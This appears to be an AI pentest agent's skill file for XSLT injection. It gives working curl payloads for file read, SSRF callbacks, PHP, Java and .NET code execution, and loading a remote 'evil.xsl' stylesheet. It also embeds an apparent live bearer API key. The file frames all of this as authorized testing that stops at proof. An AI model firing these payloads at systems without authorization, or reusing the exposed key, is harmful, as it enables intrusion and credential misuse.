---
name: xslt-injection
description: "Detect and exploit XSLT injection for server-side code execution, file read, and SSRF via malicious XSLT stylesheets processed by the application."
---

## When to use

Use after loading the owning family playbook: [injection and SSRF family](../../injection-ssrf/SKILL.md).
Apply when the target processes XML with XSLT transformations (PDF generation, report rendering, XML-to-HTML).
Use when user-supplied XML or XSL content is processed server-side.
Target file upload endpoints accepting XML/XSL, SOAP services, and report generators.
Do not use when no XML/XSLT processing is present.

## Inputs

- Authorization record naming target, environment, accounts, and test window.
- Endpoint inventory of XML/XSLT processing (PDF gen, report export, XML transform).
- Known XSLT processor (libxslt, Saxon, Xalan, .NET XslCompiledTransform, PHP XSLTProcessor).
- Baseline request and response for normal XML input.
- An owned account for authenticated tests.
- Evidence storage with redaction rules.
- OAST domain for out-of-band detection.

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, pull real-world XSLT injection techniques:

```bash
curl -sS -X POST "https://hexbrainai.com/api/v1/find_payloads" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"topic":"XSLT Injection","limit":5}'
```

## Procedure

1. **Identify XSLT-processing endpoints.** Look for PDF generation, XML transformation, report export.
2. **Detect the XSLT processor.** Inject `<xsl:value-of select="system-property('xsl:vendor')"/>` to identify the engine.
3. **Test version detection.** Inject `<xsl:value-of select="system-property('xsl:version')"/>`.
4. **Test file read — document().** Inject `<xsl:value-of select="document('/etc/hostname')"/>`.
5. **Test file read — unparsed-text (XSLT 2.0).** Inject `<xsl:value-of select="unparsed-text('/etc/hostname')"/>`.
6. **Test SSRF — document().** Inject `<xsl:value-of select="document('http://OAST_DOMAIN/xslt-ssrf')"/>`.
7. **Test PHP code execution.** Inject `<xsl:value-of select="php:function('phpinfo')"/>` for PHP XSLTProcessor.
8. **Test Java code execution.** Use `<xsl:value-of select="Runtime:exec(...)"/>` patterns for Xalan/Saxon.
9. **Test .NET code execution.** Use `<msxsl:script>` blocks for .NET XslCompiledTransform with scripting enabled.
10. **Test include/import.** Inject `<xsl:include href="http://OAST_DOMAIN/evil.xsl"/>` for external stylesheet loading.
11. **Run negative control.** Submit valid XML without injection and confirm normal behavior.
12. **Assess impact.** Classify as information disclosure, SSRF, or RCE based on results.
13. **Stop at proof.** Read one non-sensitive file or confirm OAST callback; do not escalate.
14. **Hand off.** Return to parent family, then to triage-validation.

## Example Requests

All requests MUST go through the recording proxy for evidence capture.

### XSLT processor detection — system-property

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:value-of select="system-property('"'"'xsl:vendor'"'"')"/>
  </xsl:template>
</xsl:stylesheet>' \
  "https://TARGET/api/transform"
```

### File read via document()

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('"'"'/etc/hostname'"'"')"/>
  </xsl:template>
</xsl:stylesheet>' \
  "https://TARGET/api/transform"
```

### SSRF via document() — OAST callback

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('"'"'http://OAST_DOMAIN/xslt-ssrf'"'"')"/>
  </xsl:template>
</xsl:stylesheet>' \
  "https://TARGET/api/transform"
```

### PHP code execution via php:function

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:php="http://php.net/xsl">
  <xsl:template match="/">
    <xsl:value-of select="php:function('"'"'phpversion'"'"')"/>
  </xsl:template>
</xsl:stylesheet>' \
  "https://TARGET/api/transform"
```

## Evidence requirements

- XSLT processor vendor and version from system-property.
- File read or OAST callback confirming server-side processing.
- Negative control with benign XML producing normal output.
- The specific endpoint and input vector.
- Impact classification (info disclosure, SSRF, or RCE).

## Outputs and hand-off

Produce a finding note with:
- The vulnerable endpoint and input format.
- XSLT processor identification.
- Proof of file read, SSRF, or code execution.
- Negative control evidence.

Return to the owning [injection and SSRF family](../../injection-ssrf/SKILL.md), then always hand off to [triage validation](../../triage-validation/SKILL.md). Do not expand into persistent backdoors or lateral movement.

## References

- OWASP Web Security Testing Guide: https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger Web Security Academy: https://portswigger.net/web-security
- PayloadsAllTheThings XSLT Injection: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSLT%20Injection
